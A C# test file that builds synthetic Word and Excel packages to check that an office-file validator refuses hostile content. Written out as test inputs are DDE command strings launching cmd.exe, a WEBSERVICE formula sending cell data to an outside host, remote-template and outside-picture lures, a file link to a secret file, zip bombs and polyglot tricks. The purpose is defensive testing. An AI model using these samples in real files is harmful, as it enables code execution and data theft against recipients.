using System.Buffers.Binary;
using System.IO.Compression;
using System.Text;
using OpenEtrm.Api;
using OpenEtrm.MarketData;

/// <summary>Synthetic packages, built here, that the office-file admission must accept or refuse for a stated reason.</summary>
internal static class OfficeFileChecks
{
 const string Rel="http://schemas.openxmlformats.org/officeDocument/2006/relationships/";
 const string W="http://schemas.openxmlformats.org/wordprocessingml/2006/main";
 const string S="http://schemas.openxmlformats.org/spreadsheetml/2006/main";

 // A stream that cannot seek makes the archive writer leave sizes to a data descriptor after each entry.
 sealed class Forward(Stream inner):Stream
 {
  public override bool CanRead=>false;public override bool CanSeek=>false;public override bool CanWrite=>true;
  public override long Length=>throw new NotSupportedException();
  public override long Position{get=>inner.Position;set=>throw new NotSupportedException();}
  public override void Flush()=>inner.Flush();
  public override int Read(byte[] buffer,int offset,int count)=>throw new NotSupportedException();
  public override long Seek(long offset,SeekOrigin origin)=>throw new NotSupportedException();
  public override void SetLength(long value)=>throw new NotSupportedException();
  public override void Write(byte[] buffer,int offset,int count)=>inner.Write(buffer,offset,count);
 }

 static byte[] Pack(IEnumerable<(string Name,byte[] Content)> parts,bool descriptors=false,CompressionLevel level=CompressionLevel.Optimal)
 {
  var bytes=new MemoryStream();
  using(var archive=new ZipArchive(descriptors?new Forward(bytes):bytes,ZipArchiveMode.Create,true))
   foreach(var (name,content) in parts){using var entry=archive.CreateEntry(name,level).Open();entry.Write(content);}
  return bytes.ToArray();
 }

 static byte[] Text(string value)=>Encoding.UTF8.GetBytes(value);
 static string Types(string overrides,string defaults="")=>
  "<?xml version=\"1.0\"?><Types xmlns=\"http://schemas.openxmlformats.org/package/2006/content-types\">"+
  "<Default Extension=\"rels\" ContentType=\"application/vnd.openxmlformats-package.relationships+xml\"/><Default Extension=\"xml\" ContentType=\"application/xml\"/>"+
  defaults+overrides+"</Types>";
 static string Over(string part,string type)=>$"<Override PartName=\"{part}\" ContentType=\"{type}\"/>";
 static string Rels(string relationships)=>"<Relationships xmlns=\"http://schemas.openxmlformats.org/package/2006/relationships\">"+relationships+"</Relationships>";
 static string Link(string id,string type,string target,bool external=false)=>
  $"<Relationship Id=\"{id}\" Type=\"{type}\" Target=\"{target}\"{(external?" TargetMode=\"External\"":"")}/>";

 static List<(string,byte[])> Document(string body="<w:p><w:r><w:t>Synthetic term sheet</w:t></w:r></w:p>",string relationships="",string overrides="",string defaults="")
 {
  const string word="application/vnd.openxmlformats-officedocument.wordprocessingml.";
  return [
   ("[Content_Types].xml",Text(Types(Over("/word/document.xml",word+"document.main+xml")+Over("/word/styles.xml",word+"styles+xml")+overrides,defaults))),
   ("_rels/.rels",Text(Rels(Link("rId1",Rel+"officeDocument","word/document.xml")))),
   ("word/document.xml",Text($"<w:document xmlns:w=\"{W}\" xmlns:r=\"{Rel[..^1]}\"><w:body>{body}</w:body></w:document>")),
   ("word/_rels/document.xml.rels",Text(Rels(Link("rId1",Rel+"styles","styles.xml")+relationships))),
   ("word/styles.xml",Text($"<w:styles xmlns:w=\"{W}\"/>"))];
 }

 static List<(string,byte[])> Workbook(string cells="<c r=\"A1\"><f>SUM(B1:B2)</f><v>3</v></c>",string relationships="",string overrides="",string names="")
 {
  const string sheet="application/vnd.openxmlformats-officedocument.spreadsheetml.";
  return [
   ("[Content_Types].xml",Text(Types(Over("/xl/workbook.xml",sheet+"sheet.main+xml")+Over("/xl/worksheets/sheet1.xml",sheet+"worksheet+xml")+overrides))),
   ("_rels/.rels",Text(Rels(Link("rId1",Rel+"officeDocument","xl/workbook.xml")))),
   ("xl/workbook.xml",Text($"<workbook xmlns=\"{S}\"><sheets><sheet name=\"Terms\" sheetId=\"1\"/></sheets>{names}</workbook>")),
   ("xl/_rels/workbook.xml.rels",Text(Rels(Link("rId1",Rel+"worksheet","worksheets/sheet1.xml")+relationships))),
   ("xl/worksheets/sheet1.xml",Text($"<worksheet xmlns=\"{S}\"><sheetData><row r=\"1\">{cells}</row></sheetData></worksheet>"))];
 }

 static void Admitted(string kind,byte[] file,string label)
 {
  string got;
  try{got=OfficeFile.Validate(file);}
  catch(OfficeFileRefusal refusal){throw new Exception($"Refused an ordinary file ({label}): {refusal.Reason}");}
  if(got!=kind)throw new Exception($"Named the wrong kind for {label}: {got}");
 }

 static void Refused(string reason,byte[] file,string label)
 {
  try{OfficeFile.Validate(file);}
  catch(OfficeFileRefusal refusal) when(refusal.Reason==reason&&refusal.Code=="desk_document_content"){return;}
  catch(OfficeFileRefusal refusal){throw new Exception($"Refused {label} as {refusal.Reason}, not {reason}.");}
  throw new Exception("Admitted "+label+".");
 }

 // Rewrites a package so that its first entry carries a long extra field, as a second file hidden there would.
 static byte[] Stuffed(byte[] package)
 {
  var parts=new MemoryStream();
  using(var archive=new ZipArchive(new MemoryStream(package),ZipArchiveMode.Read))
  using(var rebuilt=new ZipArchive(parts,ZipArchiveMode.Create,true))
   foreach(var source in archive.Entries){using var from=source.Open();using var to=rebuilt.CreateEntry(source.FullName).Open();from.CopyTo(to);}
  var bytes=parts.ToArray();var nameLength=BinaryPrimitives.ReadUInt16LittleEndian(bytes.AsSpan(26));
  var padding=new byte[200];var result=new byte[bytes.Length+padding.Length];
  var head=30+nameLength;bytes.AsSpan(0,head).CopyTo(result);padding.CopyTo(result,head);bytes.AsSpan(head).CopyTo(result.AsSpan(head+padding.Length));
  BinaryPrimitives.WriteUInt16LittleEndian(result.AsSpan(28),(ushort)padding.Length);
  // Every later offset and the directory's own position move by the padding.
  var end=result.Length-22;var directory=BinaryPrimitives.ReadInt32LittleEndian(result.AsSpan(end+16))+padding.Length;
  BinaryPrimitives.WriteInt32LittleEndian(result.AsSpan(end+16),directory);
  for(int at=directory,index=0;index<BinaryPrimitives.ReadUInt16LittleEndian(result.AsSpan(end+10));index++)
  {
   var offset=BinaryPrimitives.ReadInt32LittleEndian(result.AsSpan(at+42));
   if(offset>0)BinaryPrimitives.WriteInt32LittleEndian(result.AsSpan(at+42),offset+padding.Length);
   at+=46+BinaryPrimitives.ReadUInt16LittleEndian(result.AsSpan(at+28))+BinaryPrimitives.ReadUInt16LittleEndian(result.AsSpan(at+30))+BinaryPrimitives.ReadUInt16LittleEndian(result.AsSpan(at+32));
  }
  return result;
 }

 static string Field(string instruction)=>
  "<w:p><w:r><w:fldChar w:fldCharType=\"begin\"/></w:r>"+string.Concat(instruction.Chunk(3).Select(run=>$"<w:r><w:instrText>{new string(run)}</w:instrText></w:r>"))+
  "<w:r><w:fldChar w:fldCharType=\"separate\"/></w:r><w:r><w:t>result</w:t></w:r><w:r><w:fldChar w:fldCharType=\"end\"/></w:r></w:p>";

 public static void Run()
 {
  // Ordinary files, as common producers write them.
  var hyperlink=Document("<w:p><w:hyperlink r:id=\"rId2\"><w:r><w:t>terms</w:t></w:r></w:hyperlink></w:p>"+Field("PAGE \\* MERGEFORMAT")+Field("HYPERLINK \"https://example.invalid/\"")+
   "<w:p><w:fldSimple w:instr=\" NUMPAGES \"/></w:p>",Link("rId2",Rel+"hyperlink","https://example.invalid/terms",true)+Link("rId3",Rel+"hyperlink","mailto:desk@example.invalid",true));
  foreach(var descriptors in new[]{false,true})
  {
   Admitted("docx",Pack(Document(),descriptors),"a plain document");
   Admitted("docx",Pack(hyperlink,descriptors),"a document with web and mail hyperlinks and page fields");
   Admitted("xlsx",Pack(Workbook(),descriptors),"a plain workbook");
  }
  Admitted("docx",Pack(Document(),level:CompressionLevel.NoCompression),"a stored document");
  var pictured=Document(relationships:Link("rId2",Rel+"image","media/image1.png")+Link("rId3",Rel+"customXml","../customXml/item1.xml"),
   defaults:"<Default Extension=\"png\" ContentType=\"image/png\"/>");
  pictured.Add(("word/media/image1.png",[0x89,0x50,0x4E,0x47,0x0D,0x0A,0x1A,0x0A,0,0,0,0]));pictured.Add(("customXml/item1.xml",Text("<sources/>")));
  Admitted("docx",Pack(pictured),"a document with a picture and a custom data item");
  Admitted("xlsx",Pack(Workbook("<c r=\"A1\"><f>IF(B1=\"a|b\",Table1[Price]*2,0)</f></c>",names:"<definedNames><definedName name=\"Terms\">Terms!$A$1</definedName></definedNames>")),
   "a workbook with a table reference, a quoted bar and a defined name");
  Console.WriteLine("PASS ordinary documents and workbooks are admitted, with or without data descriptors");

  // Active or outside content, each for its own reason.
  const string word="application/vnd.openxmlformats-officedocument.wordprocessingml.";
  var macro=Document(relationships:Link("rId9","http://schemas.microsoft.com/office/2006/relationships/vbaProject","vbaProject.bin"),defaults:"<Default Extension=\"bin\" ContentType=\"application/vnd.ms-office.vbaProject\"/>");
  macro.Add(("word/vbaProject.bin",[1,2,3,4]));
  Refused("macro",Pack(macro),"a document with a macro project");
  var enabled=Document();enabled[0]=("[Content_Types].xml",Text(Types(Over("/word/document.xml","application/vnd.ms-word.document.macroEnabled.main+xml")+Over("/word/styles.xml",word+"styles+xml"))));
  Refused("main_part",Pack(enabled),"a macro-enabled document");
  var embedded=Document(relationships:Link("rId9",Rel+"oleObject","embeddings/oleObject1.bin"),defaults:"<Default Extension=\"bin\" ContentType=\"application/vnd.openxmlformats-officedocument.oleObject\"/>");
  embedded.Add(("word/embeddings/oleObject1.bin",[1,2,3,4]));
  Refused("embedded_object",Pack(embedded),"a document with an embedded object");
  var template=Document(overrides:Over("/word/settings.xml",word+"settings+xml"),relationships:Link("rId9",Rel+"settings","settings.xml"));
  template.Add(("word/settings.xml",Text($"<w:settings xmlns:w=\"{W}\"/>")));
  template.Add(("word/_rels/settings.xml.rels",Text(Rels(Link("rId1",Rel+"attachedTemplate","https://example.invalid/t.dotm",true)))));
  Refused("remote_template",Pack(template),"a document attached to a remote template");
  Refused("external_target",Pack(Document(relationships:Link("rId9",Rel+"image","https://example.invalid/pixel.png",true))),"a document with a remote picture");
  Refused("external_target",Pack(Document(relationships:Link("rId9",Rel+"hyperlink","file:///c:/secret.txt",true))),"a hyperlink to a local file");
  var chunk=Document(defaults:"<Default Extension=\"html\" ContentType=\"text/html\"/>");
  chunk.Add(("word/chunk.html",Text("<html/>")));
  Refused("part",Pack(chunk),"a document carrying a part of another format");
  Refused("foreign_chunk",Pack(Document(relationships:Link("rId9",Rel+"aFChunk","styles.xml"))),"a document with a foreign-format chunk relationship");
  Refused("foreign_chunk",Pack(Document("<w:altChunk r:id=\"rId1\"/>")),"a document with a foreign-format chunk element");
  foreach(var instruction in new[]{"DDEAUTO c:\\\\windows\\\\system32\\\\cmd.exe \"/k calc\"","dde excel sheet","INCLUDEPICTURE \"https://example.invalid/p.png\"","INCLUDETEXT \"\\\\\\\\host\\\\share\\\\f.docx\"","LINK Excel.Sheet.12 book"})
   Refused("field",Pack(Document(Field(instruction))),"a field split across runs: "+instruction[..8]);
  Refused("field",Pack(Document("<w:p><w:fldSimple w:instr=\"DDEAUTO x y\"/></w:p>")),"a simple data-exchange field");
  Refused("field",Pack(Document("<w:p><w:r><w:instrText>INCLUDETEXT x</w:instrText></w:r></w:p>")),"a field instruction outside any begin mark");
  const string sheet="application/vnd.openxmlformats-officedocument.spreadsheetml.";
  var linked=Workbook(relationships:Link("rId9",Rel+"externalLink","externalLinks/externalLink1.xml"),overrides:Over("/xl/externalLinks/externalLink1.xml",sheet+"externalLink+xml"));
  linked.Add(("xl/externalLinks/externalLink1.xml",Text($"<externalLink xmlns=\"{S}\"/>")));
  Refused("external_data",Pack(linked),"a workbook linked to another workbook");
  var connected=Workbook(relationships:Link("rId9",Rel+"connections","connections.xml"),overrides:Over("/xl/connections.xml",sheet+"connections+xml"));
  connected.Add(("xl/connections.xml",Text($"<connections xmlns=\"{S}\"/>")));
  Refused("external_data",Pack(connected),"a workbook with a data connection");
  var mashup=Workbook(relationships:Link("rId9",Rel+"customXml","../customXml/item1.xml"));mashup.Add(("customXml/item1.xml",Text("<DataMashup xmlns=\"http://schemas.microsoft.com/DataMashup\">AAAA</DataMashup>")));
  Refused("external_data",Pack(mashup),"a workbook with a query definition");
  foreach(var formula in new[]{"cmd|' /C calc'!A0","+cmd|'/c calc'!A1","WEBSERVICE(\"https://example.invalid/\"&A2)","1+RTD(\"server\",,\"topic\")","CALL(\"kernel32\",\"x\",\"J\")"})
   Refused("formula",Pack(Workbook($"<c r=\"A1\"><f>{formula.Replace("&","&amp;").Replace("\"","&quot;")}</f></c>")),"a formula that reaches outside: "+formula[..6]);
  Refused("formula",Pack(Workbook(names:"<definedNames><definedName name=\"Auto_Open\">cmd|'/c calc'!A1</definedName></definedNames>")),"a defined name with a data-exchange formula");
  var sheetMacro=Workbook(relationships:Link("rId9","http://schemas.microsoft.com/office/2006/relationships/xlMacrosheet","macrosheets/sheet1.xml"),overrides:Over("/xl/macrosheets/sheet1.xml","application/vnd.ms-excel.macrosheet+xml"));
  sheetMacro.Add(("xl/macrosheets/sheet1.xml",Text("<macrosheet/>")));
  Refused("macro",Pack(sheetMacro),"a workbook with a macro sheet");
  Refused("xml",Pack(Document().Select(part=>part.Item1=="word/styles.xml"?(part.Item1,Text("<!DOCTYPE x [<!ENTITY a \"b\">]><w:styles xmlns:w=\""+W+"\">&a;</w:styles>")):part)),"a part with a document type definition");
  Refused("relationship_target",Pack(Document(relationships:Link("rId9",Rel+"image","../../outside.png"))),"a relationship that leaves the package");
  Refused("main_part",Pack(Document(overrides:Over("/xl/workbook.xml",sheet+"sheet.main+xml")).Append(("xl/workbook.xml",Text($"<workbook xmlns=\"{S}\"/>")))),"a package that is a document and a workbook at once");
  var mainless=Document();mainless[0]=("[Content_Types].xml",Text(Types(Over("/word/styles.xml",word+"styles+xml"))));
  Refused("main_part",Pack(mainless),"a package with no main part");
  Console.WriteLine("PASS macros, embedded objects, remote templates and pictures, outside data, fetching fields and formulas are each refused for their reason");

  // Ways of hiding the same content from a rule: each was admitted by an earlier version of the rules.
  var lower=Document();lower[1]=("_rels/.rels",Text(Rels(Link("rId1",Rel.Replace("officeDocument","officedocument")+"officeDocument","word/document.xml"))));
  Admitted("docx",Pack(lower),"a relationship type written in another letter case, as one common suite writes it");
  foreach(var formula in new[]{"_xlfn.WEBSERVICE(\"https://example.invalid/\")","'a\"b'!A1+WEBSERVICE(\"https://example.invalid/\")","'a\"b'!A1+cmd|'/c calc'!A1+\"y\"",
   "_xlfn.IMAGE(\"https://example.invalid/p.png\")","'https://example.invalid/[b.xlsx]S'!A1","[1]Sheet1!A1","[book.xlsx]Sheet1!$A$1","\"unclosed"})
   Refused("formula",Pack(Workbook($"<c r=\"A1\"><f>{formula.Replace("&","&amp;").Replace("\"","&quot;")}</f></c>")),"a disguised outside formula: "+formula[..8]);
  Refused("formula",Pack(Workbook("<c r=\"A1\"><f>1+<f/>cmd|'/c calc'!A1</f></c>")),"a formula interrupted by an empty element");
  Refused("formula",Pack(Workbook("<c r=\"A1\"><f>"+new string('1',9000)+"</f></c>")),"a formula too long to be one");
  Refused("formula",Pack(Workbook().Select(part=>part.Item1.EndsWith("sheet1.xml")?(part.Item1,Text($"<worksheet xmlns=\"{S}\"><sheetData/><conditionalFormatting><cfRule><formula>WEBSERVICE(\"x\")</formula></cfRule></conditionalFormatting>"+
   "<dataValidations><dataValidation><formula1>1</formula1></dataValidation></dataValidations></worksheet>")):part)),"a fetching formula in conditional formatting");
  const string dde="<c r=\"A1\"><f>cmd|'/c calc'!A1</f></c>";
  var cased=Workbook(dde).Select(part=>part.Item1=="xl/worksheets/sheet1.xml"?("xl/worksheets/Sheet1.xml",part.Item2):part).ToList();
  cased[3]=("xl/_rels/workbook.xml.rels",Text(Rels(Link("rId1",Rel+"worksheet","worksheets/Sheet1.xml"))));
  Refused("formula",Pack(cased),"a worksheet whose name differs in case from its stated type");
  var themed=Workbook(dde);themed[0]=("[Content_Types].xml",Text(Types(Over("/xl/workbook.xml",sheet+"sheet.main+xml")+Over("/xl/worksheets/sheet1.xml","application/vnd.openxmlformats-officedocument.theme+xml"))));
  Refused("formula",Pack(themed),"a worksheet stated to be a theme");
  Refused("formula",Pack(Workbook(dde).Select(part=>part.Item1.EndsWith("sheet1.xml")?(part.Item1,Text(Encoding.UTF8.GetString(part.Item2).Replace(S,"http://purl.oclc.org/ooxml/spreadsheetml/main"))):part)),"a worksheet in the strict vocabulary");
  Refused("field",Pack(Document(Field("INCLUDEPICTURE \"https://example.invalid/p.png\"").Replace(W,"http://purl.oclc.org/ooxml/wordprocessingml/main"))),"a field in the strict vocabulary");
  Refused("field",Pack(Document("<w:p><w:r><w:fldChar w:fldCharType=\"begin\"/></w:r><w:r><w:instrText>INCLUDE<w:delInstrText/>TEXT x</w:instrText></w:r><w:r><w:fldChar w:fldCharType=\"end\"/></w:r></w:p>")),"a field interrupted by an empty element");
  Refused("field",Pack(Document("<w:p><w:r><w:fldChar w:fldCharType=\"begin\"/></w:r>"+Field("QUOTE \"INCLUDEPICTURE x\"")+"<w:r><w:fldChar w:fldCharType=\"end\"/></w:r></w:p>")),"a field whose kind another field produces");
  Refused("field",Pack(Document(Field("MACROBUTTON AcceptAllChangesInDoc go"))),"a field that runs a command");
  var hidden=Document(relationships:Link("rId9",Rel+"attachedTemplate","https://example.invalid/t.dotm",true),defaults:"<Default Extension=\"png\" ContentType=\"image/png\"/>");
  hidden[0]=("[Content_Types].xml",Text(Types(Over("/word/document.xml",word+"document.main+xml")+Over("/word/styles.xml",word+"styles+xml")+Over("/word/_rels/document.xml.rels","image/png"))));
  Refused("relationships_name",Pack(hidden),"relationships stated to be a picture");
  var linkedPicture=Document("<w:p><w:r><w:drawing><a:blip xmlns:a=\"http://schemas.openxmlformats.org/drawingml/2006/main\" r:link=\"rId9\"/></w:drawing></w:r></w:p>",Link("rId9",Rel+"hyperlink","https://example.invalid/p.png",true));
  Refused("external_target",Pack(linkedPicture),"a picture fetched through a relationship called a hyperlink");
  Refused("external_target",Pack(Document("<w:p><w:r><w:pict><v:imagedata xmlns:v=\"urn:schemas-microsoft-com:vml\" src=\"https://example.invalid/p.png\"/></w:pict></w:r></w:p>")),"a drawing that names an outside picture");
  var disguised=Document(defaults:"<Default Extension=\"png\" ContentType=\"image/png\"/>");disguised.Add(("word/media/image1.png",[0xD0,0xCF,0x11,0xE0,0xA1,0xB1,0x1A,0xE1,0,0]));
  Refused("part",Pack(disguised),"a binary container labelled as a picture");
  var binary=Workbook();binary[0]=("[Content_Types].xml",Text(Types(Over("/xl/workbook.xml",sheet+"sheet.main+xml")+Over("/xl/worksheets/sheet1.bin",sheet+"worksheet+xml"),"<Default Extension=\"bin\" ContentType=\"application/xml\"/>")));
  binary[3]=("xl/_rels/workbook.xml.rels",Text(Rels(Link("rId1",Rel+"worksheet","worksheets/sheet1.bin"))));binary[4]=("xl/worksheets/sheet1.bin",binary[4].Item2);
  Refused("part_extension",Pack(binary),"a worksheet under a name that is not markup");
  var misrooted=Document();misrooted[1]=("_rels/.rels",Text(Rels(Link("rId1",Rel+"officeDocument","word/styles.xml"))));
  Refused("main_part",Pack(misrooted),"a package whose root does not lead to its main part");
  Refused("external_target",Pack(Document("<w:p><w:r><w:drawing><a:hlinkClick xmlns:a=\"http://schemas.openxmlformats.org/drawingml/2006/main\" r:id=\"\" action=\"ppaction://program\"/></w:drawing></w:r></w:p>")),"a hyperlink that carries an action");
  Refused("markup_depth",Pack(Document(string.Concat(Enumerable.Repeat("<w:p>",300))+string.Concat(Enumerable.Repeat("</w:p>",300)))),"markup nested far deeper than a document is");
  Refused("markup_size",Pack(Document().Append(("customXml/item1.xml",Text("<x>"+new string(' ',OfficeFile.MaximumMarkupBytes)+"</x>")))),"one piece of markup larger than the bound");
  Console.WriteLine("PASS disguises by prefix, quoting, letter case, stated type, vocabulary, element nesting and relationship naming are refused");

  // Containers.
  var plain=Pack(Document());
  Refused("end_of_directory",Text("%PDF-1.4 synthetic"),"a PDF offered as an office file");
  Refused("end_of_directory",[0xD0,0xCF,0x11,0xE0,0xA1,0xB1,0x1A,0xE1,..new byte[600]],"a password-protected or legacy binary file");
  Refused("end_of_directory",[..plain,0],"a package with data after its directory");
  var prefixed=new byte[plain.Length+9];Text("%PDF-1.4\n").CopyTo(prefixed,0);plain.CopyTo(prefixed,9);
  Refused("directory_position",prefixed,"a PDF with an archive appended");
  if(!OfficeFile.EndsInArchive(prefixed)||OfficeFile.EndsInArchive(Text("%PDF-1.4 synthetic, with no archive directory at its end"))||!OfficeFile.EndsInArchive(Text("%PDF-1.4 PK\u0005\u0006 with a directory record whose fields say nothing true")))
   throw new Exception("A file that is a PDF and an archive at once must be recognized, and a plain PDF must not.");
  Refused("duplicate_name",Pack(Document().Append(("WORD/DOCUMENT.XML",Text("<x/>")))),"names that differ only by case");
  Refused("name",Pack(Document().Append(("word/../evil.xml",Text("<x/>")))),"a name that climbs out of its folder");
  byte[] Patched(Action<byte[],int> change){var copy=(byte[])plain.Clone();change(copy,BinaryPrimitives.ReadInt32LittleEndian(copy.AsSpan(copy.Length-6)));return copy;}
  Refused("encrypted",Patched((file,directory)=>file[directory+8]|=1),"an entry marked encrypted");
  Refused("method",Patched((file,directory)=>file[directory+10]=14),"an entry in another compression method");
  Refused("local_header",Patched((file,_)=>file[8]=0),"a local header that disagrees with the directory");
  Refused("zip64",Patched((file,directory)=>file.AsSpan(directory+24,4).Fill(0xFF)),"a ZIP64 size");
  Refused("inflated_size",Patched((file,directory)=>{BinaryPrimitives.WriteUInt32LittleEndian(file.AsSpan(directory+24),BinaryPrimitives.ReadUInt32LittleEndian(file.AsSpan(directory+24))-1);
   BinaryPrimitives.WriteUInt32LittleEndian(file.AsSpan(22),BinaryPrimitives.ReadUInt32LittleEndian(file.AsSpan(22))-1);}),"an entry that inflates past its declared size");
  Refused("checksum",Patched((file,directory)=>{file[directory+16]^=1;file[14]^=1;}),"an entry whose content does not match its checksum");
  Refused("entry_count",Pack(Enumerable.Range(0,OfficeFile.MaximumEntries+1).Select(n=>($"p{n}.xml",Text("<x/>")))),"a package with too many entries");
  var bomb=Pack(Document().Append(("word/media/big.xml",new byte[OfficeFile.MaximumInflatedBytes+1])));
  if(bomb.Length>DocumentFile.MaximumBytes)throw new Exception("The synthetic oversized package must itself fit the upload bound.");
  Refused("inflated_size",bomb,"a small package that inflates past the bound");
  // A directory record whose size field lies is still a directory record, and an extra field is not room for a file.
  var lying=(byte[])prefixed.Clone();BinaryPrimitives.WriteUInt32LittleEndian(lying.AsSpan(lying.Length-10),1);
  if(!OfficeFile.EndsInArchive(lying))throw new Exception("A PDF with an appended archive must be recognized whatever its directory record claims.");
  try{DocumentFile.Admit(Convert.ToBase64String(lying),"paper.pdf",true);throw new Exception("Admitted a PDF with an appended archive.");}
  catch(MarketDataException refusal) when(refusal.Code=="desk_document"){}
  Refused("local_header",Stuffed(plain),"a file hidden in an entry's extra field");
  Refused("name",Pack(Document().Append(("word/caf\u00e9.xml",Text("<x/>")))),"a name outside plain ASCII");
  Console.WriteLine("PASS polyglots, stray data, climbing and duplicate names, encryption, ZIP64, false sizes and checksums and oversized packages are refused");
 }
}
